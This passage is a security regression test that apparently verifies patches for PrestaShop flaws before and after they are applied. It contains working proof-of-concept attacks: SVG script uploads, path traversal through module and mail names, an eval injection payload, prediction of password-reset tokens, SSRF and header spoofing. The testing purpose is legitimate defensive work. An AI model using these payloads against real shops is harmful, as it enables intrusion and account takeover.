// patches.cjs: the catalog of this repository on a clean PrestaShop of one of its versions, with PrestAI Core
// (prestai-ci: run.sh with Core as the module and this folder as TESTS_DIR; PATCHES_DIR: this repository, its
// dist/files written by bin/build --dist).
// - the catalog accepted by Core: with the keys of Core and catalog.json.sig (PATCHES_SIGNED=1: the release), else with
//   a key made during the test and given to the code of verification (the CI, before the signature);
// - on the clean shop, every patch of this version « to apply » (every file the official one, the new ones absent),
//   every advisory fixed in this version « integrated »;
// - before the patches, the flaws seen: B17 (a customization file with the order reference alone), B18 (the reset
//   token computed from the time and the secure key), A1 to A5 when the version has the catch-up, D1 (in debug mode,
//   the profiler of Symfony read with no login, on the back office and on the Admin API, its file viewer included);
// - the patches applied by the console (--confirm=OUI, --files), each file checked against the catalog;
// - after: B8 (two orders at once, one voucher of one use: used once), B9 (a free cart asked six times at once: one
//   order), B17, B18, A1 to A5, D1 refused; normal use (an order paid by bank wire, a free order with a voucher, the list
//   of the cart rules filtered, the notifications, the export of the customers, the profiler for a logged-in employee);
// - reverted by the console: every file back to the official one, the new ones removed, B17 and D1 seen again.
'use strict';
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { execFileSync } = require('child_process');
const ci = require(process.env.PRESTAI_CI_TEST);

const ROOT = process.env.PATCHES_DIR || path.resolve(__dirname, '..', '..');
const PASSWD = 'Pr3staiSecu!2026';

ci.run(async (t) => {
  const json = (text) => {
    try {
      return JSON.parse(String(text).slice(String(text).indexOf('{')));
    } catch (error) {
      return null;
    }
  };
  const brief = (value) => String(JSON.stringify(value)).slice(0, 700);
  const b64 = (value) => Buffer.from(value).toString('base64');
  const php = (code) => t.php(`Module::getInstanceByName('prestaicore');\n${code}`);
  const root = (cmd) => execFileSync('docker', ['exec', t.env.ps, 'sh', '-c', cmd], { encoding: 'utf8' });
  const cli = (...args) => {
    try {
      return { code: 0, out: execFileSync('docker', ['exec', '-u', 'www-data', '-w', '/var/www/html', t.env.ps, 'php', 'bin/console', 'prestai:security:patches', ...args],
        { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }) };
    } catch (error) {
      return { code: error.status, out: String(error.stdout || '') };
    }
  };
  // The catalog writes {admin}/ for the back-office folder; in the shop it is the renamed admin directory.
  const onDisk = (file) => `/var/www/html/${file.replace('{admin}/', `${t.env.admin}/`)}`;
  const shaIn = (file) => root(`[ -f ${onDisk(file)} ] && sha256sum ${onDisk(file)} | cut -d' ' -f1 || echo absent`).trim();
  const stamp = () => String(Date.now()) + crypto.randomBytes(2).toString('hex');
  const base = t.env.base;
  const admin = `${base}/${t.env.admin}`;

  const catalogBytes = fs.readFileSync(path.join(ROOT, 'catalog', 'catalog.json'));
  const catalog = JSON.parse(catalogBytes);
  const version = String(php('echo _PS_VERSION_;')).trim();
  const patches = Object.entries(catalog.patches).filter(([, p]) => p.versions[version]).map(([key, p]) => Object.assign({ key, files: p.versions[version] }, p));
  const keys = patches.map((p) => p.key);
  const has = (key) => keys.includes(key);
  t.check(`PrestaShop ${version} : ${patches.length} correctif(s) du catalogue ${catalog.number} pour cette version (${keys.join(', ') || 'aucun'})`, patches.length > 0, keys);

  // The patched files in the shop, as --files reads them.
  const dist = path.join(ROOT, 'dist', 'files');
  t.check('Fichiers corrigés construits (bin/build --dist)', fs.existsSync(dist) && patches.every((p) => p.files.every((f) => fs.existsSync(path.join(dist, f.after)))), dist);
  root('rm -rf /tmp/prestai-patches && mkdir -p /tmp/prestai-patches');
  execFileSync('docker', ['cp', dist + '/.', `${t.env.ps}:/tmp/prestai-patches/files`]);
  root('chown -R www-data:www-data /tmp/prestai-patches && chmod -R a+rX /tmp/prestai-patches');

  // The logs as they are before the test: what the attacks leave there is checked, then removed (run.sh reads them).
  const marks = php(`$files = [];
foreach (glob(_PS_ROOT_DIR_ . '/var/logs/*.log') ?: [] as $file) { clearstatcache(true, $file); $files[basename($file)] = filesize($file); }
echo json_encode(['log' => (int) Db::getInstance()->getValue('SELECT MAX(id_log) FROM ' . _DB_PREFIX_ . 'log'), 'files' => $files]);`);

  // 1. The catalog accepted by Core.
  let accepted;
  if (process.env.PATCHES_SIGNED === '1') {
    const signature = fs.readFileSync(path.join(ROOT, 'catalog', 'catalog.json.sig'));
    accepted = json(php(`echo json_encode(PrestaiCoreSecurityCatalog::accept(base64_decode('${b64(catalogBytes)}'), base64_decode('${b64(signature)}')));`)) || {};
    t.check('Catalogue signé : accepté par Core avec ses propres clés (principale ou secours)', accepted.ok === true && accepted.number === catalog.number, brief(accepted));
  } else {
    accepted = json(php(`$key = openssl_pkey_new(['curve_name' => 'prime256v1', 'private_key_type' => OPENSSL_KEYTYPE_EC]);
$json = base64_decode('${b64(catalogBytes)}');
openssl_sign($json, $signature, $key, OPENSSL_ALGO_SHA256);
echo json_encode(PrestaiCoreSecurityCatalog::accept($json, $signature, ['ci0000000000test' => openssl_pkey_get_details($key)['key']]));`)) || {};
    t.check('Catalogue non signé (avant la publication) : accepté par Core avec une clé de test donnée au code', accepted.ok === true && accepted.number === catalog.number, brief(accepted));
  }

  // 2. The state on the clean shop.
  const state = () => json(php(`PrestaiCoreSecurityCatalog::reset();
$s = PrestaiCoreSecurityState::compute();
echo json_encode(['advisories' => array_map(function ($a) { return $a['state'] . ':' . $a['reason']; }, $s['advisories']), 'patches' => array_map(function ($p) { return $p['status']; }, $s['patches'])]);`)) || {};
  let s = state();
  const expected = {};
  for (const advisory of catalog.advisories) {
    if (advisory.fixed_in && cmp(version, advisory.fixed_in) >= 0 && cmp(version, advisory.from) >= 0) {
      expected[advisory.id] = 'integrated';
    } else if (advisory.way === 'patch' && has(advisory.patch)) {
      expected[advisory.id] = 'to_apply';
    }
  }
  const wrong = Object.entries(expected).filter(([id, st]) => !String((s.advisories || {})[id]).startsWith(st + ':')).map(([id]) => `${id}=${(s.advisories || {})[id]}`);
  t.check('Boutique propre : chaque correctif de cette version « à appliquer » (fichiers officiels), chaque avis corrigé dans cette version « intégré »',
    keys.every((k) => (s.patches || {})[k] === 'to_apply') && wrong.length === 0, brief({ patches: s.patches, wrong }));
  for (const patch of patches) {
    const off = patch.files.filter((f) => shaIn(f.path) !== (f.before === 'absent' ? 'absent' : f.before)).map((f) => f.path);
    t.check(`${patch.key} : fichiers de la boutique propre identiques aux empreintes « avant » du catalogue (${patch.files.length})`, off.length === 0, off);
  }

  // The flaws, each one a function giving what an attacker gets.
  const customer = (prefix, run) => json(php(`$stamp = '${run}';
$hashing = new PrestaShop\\PrestaShop\\Core\\Crypto\\Hashing();
$c = new Customer(); $c->firstname = 'Secu'; $c->lastname = 'Proof'; $c->email = '${prefix}-' . $stamp . '@example.com';
$c->passwd = $hashing->hash('${PASSWD}'); $c->id_lang = (int) Configuration::get('PS_LANG_DEFAULT'); $c->active = 1; $c->add();
echo json_encode(['id' => (int) $c->id, 'email' => $c->email, 'secure_key' => $c->secure_key]);`)) || {};

  // B17: an order whose product carries a customization file, the file asked with no cookie.
  const b17 = async () => {
    const run = stamp();
    const order = json(php(`$stamp = '${run}';
Context::getContext()->container = PrestaShop\\PrestaShop\\Adapter\\ContainerBuilder::getContainer('front', _PS_MODE_DEV_);
Configuration::updateValue('PS_ORDER_OUT_OF_STOCK', 1);
$db = Db::getInstance();
$idLang = (int) Configuration::get('PS_LANG_DEFAULT');
$idProduct = (int) $db->getValue('SELECT id_product FROM ' . _DB_PREFIX_ . 'product WHERE active = 1 ORDER BY id_product');
$idCarrier = (int) $db->getValue('SELECT id_carrier FROM ' . _DB_PREFIX_ . 'carrier WHERE active = 1 AND deleted = 0 ORDER BY id_carrier');
$idField = (int) $db->getValue('SELECT id_customization_field FROM ' . _DB_PREFIX_ . 'customization_field WHERE id_product = ' . $idProduct . ' AND type = ' . Product::CUSTOMIZE_FILE . ' AND is_deleted = 0');
if (!$idField) {
    $db->insert('customization_field', ['id_product' => $idProduct, 'type' => Product::CUSTOMIZE_FILE, 'required' => 0, 'is_module' => 0, 'is_deleted' => 0]);
    $idField = (int) $db->Insert_ID();
    foreach (Language::getIDs(false) as $id) { $db->insert('customization_field_lang', ['id_customization_field' => $idField, 'id_lang' => $id, 'id_shop' => 1, 'name' => 'Logo']); }
    $db->update('product', ['customizable' => 1, 'uploadable_files' => 1], 'id_product = ' . $idProduct);
    $db->update('product_shop', ['customizable' => 1, 'uploadable_files' => 1], 'id_product = ' . $idProduct);
}
$hashing = new PrestaShop\\PrestaShop\\Core\\Crypto\\Hashing();
$c = new Customer(); $c->firstname = 'Secu'; $c->lastname = 'Upload'; $c->email = 'secu-b17-' . $stamp . '@example.com';
$c->passwd = $hashing->hash('${PASSWD}'); $c->id_lang = $idLang; $c->active = 1; $c->add();
$a = new Address(); $a->id_customer = $c->id; $a->alias = 'Home'; $a->firstname = 'Secu'; $a->lastname = 'Upload'; $a->address1 = '1 rue de la Paix';
$a->postcode = '75002'; $a->city = 'Paris'; $a->id_country = (int) Country::getByIso('FR'); $a->phone = '0102030405'; $a->add();
$g = new Guest(); $g->id_customer = $c->id; $g->add();
$cart = new Cart(); $cart->id_guest = (int) $g->id; $cart->id_customer = $c->id; $cart->id_address_delivery = $a->id; $cart->id_address_invoice = $a->id; $cart->id_lang = $idLang;
$cart->id_currency = (int) Configuration::get('PS_CURRENCY_DEFAULT'); $cart->id_carrier = $idCarrier; $cart->secure_key = $c->secure_key; $cart->id_shop = 1; $cart->add();
$context = Context::getContext(); $context->cart = $cart; $context->customer = $c; $context->currency = new Currency((int) $cart->id_currency); $context->language = new Language($idLang); $context->shop = new Shop(1);
$file = md5(uniqid((string) $stamp, true));
file_put_contents(_PS_UPLOAD_DIR_ . $file, 'PRESTAI-B17-SECRET-' . $stamp);
file_put_contents(_PS_UPLOAD_DIR_ . $file . '_small', 'PRESTAI-B17-SMALL-' . $stamp);
$db->insert('customization', ['id_product_attribute' => 0, 'id_address_delivery' => (int) $a->id, 'id_cart' => (int) $cart->id, 'id_product' => $idProduct, 'quantity' => 0, 'in_cart' => 0]);
$idCustomization = (int) $db->Insert_ID();
$db->insert('customized_data', ['id_customization' => $idCustomization, 'type' => Product::CUSTOMIZE_FILE, 'index' => $idField, 'value' => $file, 'id_module' => 0, 'price' => 0, 'weight' => 0]);
$cart->updateQty(1, $idProduct, 0, $idCustomization);
$db->update('customization', ['quantity' => 1, 'in_cart' => 1, 'id_address_delivery' => (int) $a->id], 'id_customization = ' . $idCustomization);
$cart->setDeliveryOption([(int) $a->id => $idCarrier . ',']); $cart->update();
$module = Module::getInstanceByName('ps_wirepayment');
$module->validateOrder((int) $cart->id, (int) Configuration::get('PS_OS_BANKWIRE'), (float) $cart->getOrderTotal(true, Cart::BOTH), 'Bank wire', null, [], null, false, $c->secure_key);
$order = new Order((int) $module->currentOrder);
echo json_encode(['order' => (int) $order->id, 'reference' => $order->reference, 'secure_key' => $order->secure_key, 'file' => $file]);`)) || {};
    const ask = async (query) => {
      const response = await fetch(`${base}/index.php?controller=upload&file=${order.file}${query}`, { redirect: 'follow' });
      return (await response.text()).includes(`PRESTAI-B17-SECRET-${run}`) ? 'fichier' : 'refus';
    };
    return { order: order.order, refOnly: await ask(`&reference=${order.reference}`), withKey: await ask(`&reference=${order.reference}&secure_key=${order.secure_key}`),
      wrongKey: await ask(`&reference=${order.reference}&secure_key=00000000000000000000000000000000`) };
  };

  // B18: a customer and an employee ask a new password; the token computed from the time and the secure key.
  const b18 = async () => {
    const run = stamp();
    const d = json(php(`$stamp = '${run}';
$hashing = new PrestaShop\\PrestaShop\\Core\\Crypto\\Hashing();
$idLang = (int) Configuration::get('PS_LANG_DEFAULT');
$c = new Customer(); $c->firstname = 'Secu'; $c->lastname = 'Reset'; $c->email = 'secu-b18-' . $stamp . '@example.com';
$c->passwd = $hashing->hash('${PASSWD}'); $c->id_lang = $idLang; $c->active = 1; $c->add();
$t1 = time(); $c->stampResetPasswordToken(); $c->update(); $t2 = time();
$token = (string) Db::getInstance()->getValue('SELECT reset_password_token FROM ' . _DB_PREFIX_ . 'customer WHERE id_customer = ' . (int) $c->id);
$predicted = '';
for ($t = $t1 - 2; $t <= $t2 + 2; ++$t) { if (hash_equals($token, sha1($t . $c->id . '-' . $c->secure_key))) { $predicted = $token; } }
$e = new Employee(); $e->firstname = 'Secu'; $e->lastname = 'Reset'; $e->email = 'secu-b18-' . $stamp . '@example.com';
$e->passwd = $hashing->hash('${PASSWD}'); $e->id_profile = 1; $e->id_lang = $idLang; $e->active = 1; $e->default_tab = 1; $e->add();
$e->stampResetPasswordToken(); $e->update();
echo json_encode(['id' => (int) $c->id, 'secure_key' => $c->secure_key, 'token' => $token, 'predictable' => $predicted !== '', 'computed' => sha1($t1 . $c->id . '-' . $c->secure_key),
  'employee' => (int) $e->id, 'employee_token' => (string) Db::getInstance()->getValue('SELECT reset_password_token FROM ' . _DB_PREFIX_ . 'employee WHERE id_employee = ' . (int) $e->id)]);`)) || {};
    const front = async (token) => {
      const html = await (await fetch(`${base}/index.php?controller=password&token=${d.secure_key}&id_customer=${d.id}&reset_token=${token}`)).text();
      return /name="passwd"/.test(html) ? 'formulaire' : 'refus';
    };
    const passwd = () => String(php(`echo Db::getInstance()->getValue('SELECT passwd FROM ' . _DB_PREFIX_ . 'employee WHERE id_employee = ${Number(d.employee) || 0}');`)).trim();
    const back = async (token) => {
      const page = await t.page();
      const url = `${admin}/index.php/reset-password/${token}`;
      await page.goto(url);
      const csrf = await page.evaluate(() => (document.querySelector('input[name="reset_password[_token]"]') || {}).value || '');
      const before = passwd();
      await page.context().request.post(url, { form: { 'reset_password[new_password][first]': 'Nouveau-Secu-2026!', 'reset_password[new_password][second]': 'Nouveau-Secu-2026!', 'reset_password[_token]': csrf } });
      await page.context().close();
      return passwd() !== before ? 'changé' : 'refus';
    };
    return { predictable: d.predictable, computed: await front(d.computed), stored: await front(d.token), employeeWrong: await back('0123456789abcdef0123456789abcdef01234567'), employeeStored: await back(d.employee_token) };
  };

  // The back office, logged in as the administrator (or another employee).
  const login = async (email = t.env.adminMail, passwd = t.env.adminPasswd) => {
    const page = await t.page();
    await page.goto(`${admin}/index.php?controller=AdminLogin`);
    await page.fill('#email', email);
    await page.fill('#passwd', passwd);
    await Promise.all([page.waitForLoadState('networkidle'), page.click('#submit_login')]);
    return page;
  };
  const linkTo = (page, part) => page.evaluate((p) => { const a = [...document.querySelectorAll('a[href]')].find((x) => x.href.includes(p)); return a ? a.href : null; }, part);

  // B2: an SVG carrying a script, sent through the file manager (img/cms/) and through the shop logo form.
  const b2 = async () => {
    const run = stamp();
    const evil = `<?xml version="1.0"?>\n<svg xmlns="http://www.w3.org/2000/svg"><script>alert('PRESTAI-B2-${run}')</script></svg>\n`;
    const page = await login();
    const out = { run };
    // The file manager: a dialog page sets the session witness, then the upload lands in img/cms/.
    await page.goto(`${admin}/filemanager/dialog.php?type=1&popup=1&field_id=x&lang=en`);
    const name = `b2-${run}.svg`;
    const upload = await page.context().request.post(`${admin}/filemanager/upload.php`, {
      multipart: { path: '', path_thumb: '', type: '0', lang: 'en', popup: '1', field_id: 'x', fldr: '', file: { name, mimeType: 'image/svg+xml', buffer: Buffer.from(evil) } },
    });
    out.managerStatus = upload.status();
    out.manager = root(`ls /var/www/html/img/cms/ 2>/dev/null | grep -F ${JSON.stringify('b2-' + run)} || echo none`).trim();
    out.managerServed = out.manager !== 'none' ? (await (await fetch(`${base}/img/cms/${out.manager.split('\n')[0]}`)).text()).includes(`PRESTAI-B2-${run}`) : false;
    root(`rm -f /var/www/html/img/cms/b2-${run}* 2>/dev/null || true`);
    // The shop logo: Design > Theme & Logo, the header logo field (LogoUploader). The page is reached by its menu
    // link, which carries the admin token (a bare URL lands on the « compromised link » page).
    const logo = await login();
    const themesHref = await logo.evaluate(() => { const a = [...document.querySelectorAll('a[href]')].find((x) => x.href.includes('improve/design/themes') && x.href.includes('_token=')); return a ? a.href : null; });
    if (themesHref) {
      await logo.goto(themesHref);
      await logo.waitForLoadState('networkidle');
    }
    const formInfo = await logo.evaluate(() => {
      const file = document.querySelector('input[type="file"][name*="header_logo"]');
      if (!file) { return null; }
      const form = file.closest('form');
      const tokenInput = form ? form.querySelector('input[name$="[_token]"]') : null;
      return { action: form ? form.action : null, field: file.name, tokenName: tokenInput ? tokenInput.name : null, tokenValue: tokenInput ? tokenInput.value : null };
    });
    if (formInfo && formInfo.action && formInfo.field) {
      const multipart = { [formInfo.field]: { name: `logo-${run}.svg`, mimeType: 'image/svg+xml', buffer: Buffer.from(evil) } };
      if (formInfo.tokenName) { multipart[formInfo.tokenName] = formInfo.tokenValue; }
      const res = await logo.context().request.post(formInfo.action, { multipart });
      const stored = String(php(`echo (string) Configuration::get('PS_LOGO');`)).trim();
      out.logoStatus = res.status();
      out.logo = /\.svg$/i.test(stored) && root(`[ -f /var/www/html/img/${stored} ] && grep -l PRESTAI-B2-${run} /var/www/html/img/${stored} >/dev/null 2>&1 && echo evil || echo clean`).trim() === 'evil' ? 'déposé' : 'refus';
    } else {
      out.logo = 'formulaire introuvable';
    }
    await page.context().close();
    await logo.context().close();
    return out;
  };

  // B10: an employee allowed to add to an order but not to edit it; adding a product to an existing order.
  const b10 = async () => {
    const run = stamp();
    const data = json(php(`$stamp = '${run}';
global $kernel;
$kernel = new FrontKernel(_PS_MODE_DEV_ ? 'dev' : 'prod', (bool) _PS_MODE_DEV_);
$kernel->boot();
Context::getContext()->container = $kernel->getContainer();
$hashing = new PrestaShop\\PrestaShop\\Core\\Crypto\\Hashing();
$idLang = (int) Configuration::get('PS_LANG_DEFAULT');
$p = new Profile(); foreach (Language::getIDs(false) as $id) { $p->name[$id] = 'Secu Adder ' . $stamp; } $p->add();
$access = new Access();
$idTab = (int) Tab::getIdFromClassName('AdminOrders');
$access->updateLgcAccess((int) $p->id, $idTab, 'view', true);
$access->updateLgcAccess((int) $p->id, $idTab, 'add', true);
$e = new Employee(); $e->firstname = 'Secu'; $e->lastname = 'Adder'; $e->email = 'secu-b10-' . $stamp . '@example.com';
$e->passwd = $hashing->hash('${PASSWD}'); $e->id_profile = (int) $p->id; $e->id_lang = $idLang; $e->active = 1; $e->default_tab = $idTab; $e->add();
$granted = json_encode(['view' => (bool) Profile::getProfileAccess((int) $p->id, $idTab)['view'], 'add' => (bool) Profile::getProfileAccess((int) $p->id, $idTab)['add'], 'edit' => (bool) Profile::getProfileAccess((int) $p->id, $idTab)['edit']]);
$c = new Customer(); $c->firstname = 'Secu'; $c->lastname = 'Buyer'; $c->email = 'secu-b10c-' . $stamp . '@example.com';
$c->passwd = $hashing->hash('${PASSWD}'); $c->id_lang = $idLang; $c->active = 1; $c->add();
$a = new Address(); $a->id_customer = $c->id; $a->alias = 'Home'; $a->firstname = 'Secu'; $a->lastname = 'Buyer'; $a->address1 = '1 rue de la Paix';
$a->postcode = '75002'; $a->city = 'Paris'; $a->id_country = (int) Country::getByIso('FR'); $a->phone = '0102030405'; $a->add();
$simple = 'SELECT p.id_product FROM ' . _DB_PREFIX_ . 'product p INNER JOIN ' . _DB_PREFIX_ . 'stock_available s ON s.id_product = p.id_product AND s.id_product_attribute = 0 WHERE p.active = 1 AND s.quantity > 0 AND NOT EXISTS (SELECT 1 FROM ' . _DB_PREFIX_ . 'product_attribute pa WHERE pa.id_product = p.id_product)';
$idProduct = (int) Db::getInstance()->getValue($simple . ' ORDER BY p.id_product');
$idCarrier = (int) Db::getInstance()->getValue('SELECT id_carrier FROM ' . _DB_PREFIX_ . 'carrier WHERE active = 1 AND deleted = 0 ORDER BY id_carrier');
$cart = new Cart(); $cart->id_customer = $c->id; $cart->id_address_delivery = $a->id; $cart->id_address_invoice = $a->id; $cart->id_lang = $idLang;
$cart->id_currency = (int) Configuration::get('PS_CURRENCY_DEFAULT'); $cart->id_carrier = $idCarrier; $cart->secure_key = $c->secure_key; $cart->id_shop = 1; $cart->add();
$context = Context::getContext(); $context->cart = $cart; $context->customer = $c; $context->currency = new Currency((int) $cart->id_currency); $context->language = new Language($idLang); $context->shop = new Shop(1);
$cart->updateQty(1, $idProduct, 0); $cart->setDeliveryOption([(int) $a->id => $idCarrier . ',']); $cart->update();
$module = Module::getInstanceByName('ps_wirepayment');
$module->validateOrder((int) $cart->id, (int) Configuration::get('PS_OS_PAYMENT'), (float) $cart->getOrderTotal(true, Cart::BOTH), 'Bank wire', null, [], null, false, $c->secure_key);
$order = (int) $module->currentOrder;
$other = (int) Db::getInstance()->getValue($simple . ' AND p.id_product <> ' . $idProduct . ' ORDER BY p.id_product');
echo json_encode(['employee' => $e->email, 'order' => $order, 'product' => $other ?: $idProduct, 'granted' => json_decode($granted, true)]);`)) || {};
    const employee = await login(data.employee, PASSWD);
    const token = new URL(employee.url()).searchParams.get('_token')
      || await employee.evaluate(() => { const a = [...document.querySelectorAll('a[href*="_token="]')][0]; return a ? new URL(a.href).searchParams.get('_token') : null; });
    // The order page of the back office adds a product by XHR; without the header a denial redirects (302, then 200
    // once followed) instead of the 403 the controller answers to an XHR. The header makes the request the real one.
    const response = await employee.context().request.post(`${admin}/index.php/sell/orders/${data.order}/products?_token=${token}`, {
      headers: { 'X-Requested-With': 'XMLHttpRequest', Accept: 'application/json' },
      form: { product_id: data.product, combination_id: '0', price_tax_incl: '10', price_tax_excl: '10', quantity: '1', free_shipping: '0' },
    });
    const count = Number(String(php(`echo (int) Db::getInstance()->getValue('SELECT COUNT(*) FROM ' . _DB_PREFIX_ . 'order_detail WHERE id_order = ' . ${Number(data.order)} . ' AND product_id = ' . ${Number(data.product)});`)).trim()) || 0;
    await employee.context().close();
    return { granted: data.granted, status: response.status(), added: count > 0 };
  };

  // B12: a crafted module name climbs out of the modules folder; getAllModuleFiles includes its translation file. In
  // the back office initFormModules reaches it with the module field over a Symfony page whose legacy token is built in
  // the page; the test exercises the method, where the patch adds the guard « only an installed module ». A witness
  // translation file under img/ writes a marker when included; before the patch it is, after it is not.
  const b12 = async () => {
    const run = stamp();
    const included = String(php(`global $kernel;
$kernel = new FrontKernel(_PS_MODE_DEV_ ? 'dev' : 'prod', (bool) _PS_MODE_DEV_);
$kernel->boot();
Context::getContext()->container = $kernel->getContainer();
$idLang = (int) Configuration::get('PS_LANG_DEFAULT');
$iso = Language::getIsoById($idLang);
Context::getContext()->language = new Language($idLang);
$dir = _PS_ROOT_DIR_ . '/img/prestai-b12-${run}';
@mkdir($dir . '/translations', 0777, true);
file_put_contents($dir . '/translations/' . $iso . '.php', "<?php @mkdir('/tmp/prestai-patches', 0777, true); file_put_contents('/tmp/prestai-patches/b12-${run}.txt', 'PRESTAI-B12-${run}');");
@unlink('/tmp/prestai-patches/b12-${run}.txt');
$ctrl = (new ReflectionClass('AdminTranslationsController'))->newInstanceWithoutConstructor();
$fn = Closure::bind(function ($modules, $lang) {
    $this->type_selected = 'modules';
    $this->theme_selected = false;
    $this->translations_informations = ['modules' => ['dir' => _PS_MODULE_DIR_]];
    $this->lang_selected = new Language((int) Configuration::get('PS_LANG_DEFAULT'));
    return $this->getAllModuleFiles($modules, null, $lang, true);
}, $ctrl, get_class($ctrl));
try { $fn(['prestaicore/../../img/prestai-b12-${run}'], $iso); } catch (Throwable $e) {
}
$hit = is_file('/tmp/prestai-patches/b12-${run}.txt');
@unlink($dir . '/translations/' . $iso . '.php');
@rmdir($dir . '/translations');
@rmdir($dir);
@unlink('/tmp/prestai-patches/b12-${run}.txt');
echo $hit ? 'inclus' : 'refus';`)).trim();
    return { included };
  };

  // B14: a mail name in ../ climbs out of the mails folder; submitTranslationsMails writes the file there because the
  // mail-name check runs only for a name with a pipe (a module mail). The test exercises the method, where the patch
  // moves the check out so it always runs. core_mail, no pipe: before the patch the write lands outside the mails
  // folder (in /tmp), after it is refused.
  const b14 = async () => {
    const run = stamp();
    const written = String(php(`global $kernel;
$kernel = new FrontKernel(_PS_MODE_DEV_ ? 'dev' : 'prod', (bool) _PS_MODE_DEV_);
$kernel->boot();
Context::getContext()->container = $kernel->getContainer();
$idLang = (int) Configuration::get('PS_LANG_DEFAULT');
$iso = Language::getIsoById($idLang);
Context::getContext()->language = new Language($idLang);
@mkdir('/tmp/prestai-patches', 0777, true);
@unlink('/tmp/prestai-patches/b14-${run}.txt');
$_POST['core_mail'] = ['txt' => ['../../../../../../tmp/prestai-patches/b14-${run}' => 'PRESTAI-B14-${run}']];
$_GET['core_mail'] = $_POST['core_mail'];
$_REQUEST['core_mail'] = $_POST['core_mail'];
$ctrl = (new ReflectionClass('AdminTranslationsController'))->newInstanceWithoutConstructor();
$fn = Closure::bind(function () use ($idLang, $iso) {
    $this->type_selected = 'mails';
    $this->theme_selected = false;
    $this->lang_selected = new Language($idLang);
    $this->translations_informations = ['mails' => ['dir' => _PS_MAIL_DIR_ . $iso . '/']];
    return $this->submitTranslationsMails();
}, $ctrl, get_class($ctrl));
try { $fn(); } catch (Throwable $e) {
}
$hit = is_file('/tmp/prestai-patches/b14-${run}.txt');
@unlink('/tmp/prestai-patches/b14-${run}.txt');
echo $hit ? 'écrit' : 'refus';`)).trim();
    return { written };
  };

  // B15: a debug cookie name carrying PHP; createDebugModeFromConfiguration builds the expression written verbatim
  // into config/defines.inc.php as _PS_MODE_DEV_. Nothing is written to disk here: the flaw is shown at the expression
  // built (the eval slips in), the fix at the exception thrown instead. The write guard (changePsModeDevValue) and the
  // shared validator (isValidDebugCookieString, added by the patch) are only exercised with the patch applied — on the
  // clean shop changePsModeDevValue would write the payload into the defines file, and the validator does not exist.
  const b15 = (patched) => json(php(`$debug = new PrestaShop\\PrestaShop\\Adapter\\Debug\\DebugMode();
$payload = ['debug_mode' => true, 'debug_cookie_name' => "x']) || eval(\\$_GET['c']); //", 'debug_cookie_value' => ''];
$out = [];
try { $expr = $debug->createDebugModeFromConfiguration($payload); $out['expr'] = Tools::substr($expr, 0, 80); $out['injected'] = strpos($expr, 'eval(') !== false; }
catch (Throwable $e) { $out['expr'] = 'refus'; $out['injected'] = false; }
if (${patched ? 'true' : 'false'}) {
    $out['rejected'] = !PrestaShop\\PrestaShop\\Adapter\\Debug\\DebugMode::isValidDebugCookieString($payload['debug_cookie_name']);
    try { $debug->changePsModeDevValue("isset(\\$_COOKIE['x']) || eval(\\$_GET['c']); //"); $out['writeGuard'] = 'écrit'; }
    catch (Throwable $e) { $out['writeGuard'] = 'refus'; }
}
echo json_encode($out);`)) || {};

  // A1 to A5: the catch-up of 9.1.5 (versions before 9.1.5).
  const catchUp = async () => {
    const run = stamp();
    const data = json(php(`$stamp = '${run}';
$hashing = new PrestaShop\\PrestaShop\\Core\\Crypto\\Hashing();
$idLang = (int) Configuration::get('PS_LANG_DEFAULT');
$e = new Employee(); $e->firstname = 'Secu'; $e->lastname = 'Translator'; $e->email = 'secu-translator-' . $stamp . '@example.com';
$e->passwd = $hashing->hash('${PASSWD}'); $e->id_profile = 3; $e->id_lang = $idLang; $e->active = 1; $e->default_tab = (int) Tab::getIdFromClassName('AdminTranslations'); $e->add();
foreach (['CIA3ONE', 'CIA3TWO'] as $code) {
    if (!CartRule::getIdByCode($code)) {
        $r = new CartRule(); foreach (Language::getIDs(false) as $id) { $r->name[$id] = 'Secu ' . $code; }
        $r->code = $code; $r->reduction_percent = 5; $r->quantity = 10; $r->quantity_per_user = 1; $r->date_from = date('Y-m-d H:i:s', time() - 3600);
        $r->date_to = date('Y-m-d H:i:s', time() + 86400 * 30); $r->active = 1; $r->add();
    }
}
$c = new Customer(); $c->firstname = 'Secu'; $c->lastname = 'Formula'; $c->email = 'secu-formula-' . $stamp . '@example.com';
$c->passwd = $hashing->hash('${PASSWD}'); $c->id_lang = $idLang; $c->active = 1; $c->add();
Db::getInstance()->update('customer', ['lastname' => '=1+2'], 'id_customer = ' . (int) $c->id);
echo json_encode(['translator' => $e->email]);`)) || {};
    const out = {};
    // A1: an image of the CSV import asked from the internal network (a server of the test on 127.0.0.1:9999).
    root(`cat > /tmp/prestai-patches/a1-router.php <<'PHP'
<?php
file_put_contents('/tmp/prestai-patches/ssrf.log', date('c') . ' ' . $_SERVER['REQUEST_URI'] . "\\n", FILE_APPEND);
header('Content-Type: image/jpeg');
$im = imagecreatetruecolor(8, 8); imagejpeg($im); imagedestroy($im);
PHP
rm -f /tmp/prestai-patches/ssrf.log; chmod a+r /tmp/prestai-patches/a1-router.php; (php -S 127.0.0.1:9999 /tmp/prestai-patches/a1-router.php > /dev/null 2>&1 &); sleep 1`);
    const copied = json(php(`$image = new Image(); $image->id_product = 1; $image->position = Image::getHighestPosition(1) + 1; $image->add();
$method = new ReflectionMethod('AdminImportController', 'copyImg'); $method->setAccessible(true);
$ok = $method->invoke(null, 1, (int) $image->id, 'http://127.0.0.1:9999/internal-admin/secret.jpg', 'products', false);
$image->delete();
echo json_encode(['copied' => (bool) $ok]);`)) || {};
    const reached = Number(root('[ -f /tmp/prestai-patches/ssrf.log ] && wc -l < /tmp/prestai-patches/ssrf.log || echo 0').trim()) || 0;
    // The bracket keeps pkill from matching its own shell, whose command line holds the pattern.
    root('pkill -f "php -S 127.0.0.1:999[9]" || true');
    out.A1 = copied.copied || reached > 0 ? 'réseau interne atteint' : 'refus';
    // A2: maintenance open to 1.2.3.4 only; the address written by the visitor in X-Forwarded-For.
    const was = json(php(`echo json_encode(['enable' => Configuration::get('PS_SHOP_ENABLE'), 'ips' => Configuration::get('PS_MAINTENANCE_IP')]);`)) || {};
    php(`Configuration::updateValue('PS_SHOP_ENABLE', 0); Configuration::updateValue('PS_MAINTENANCE_IP', '1.2.3.4'); echo 'ok';`);
    const spoofed = (await fetch(`${base}/`, { headers: { 'X-Forwarded-For': '1.2.3.4, 5.6.7.8' }, redirect: 'manual' })).status;
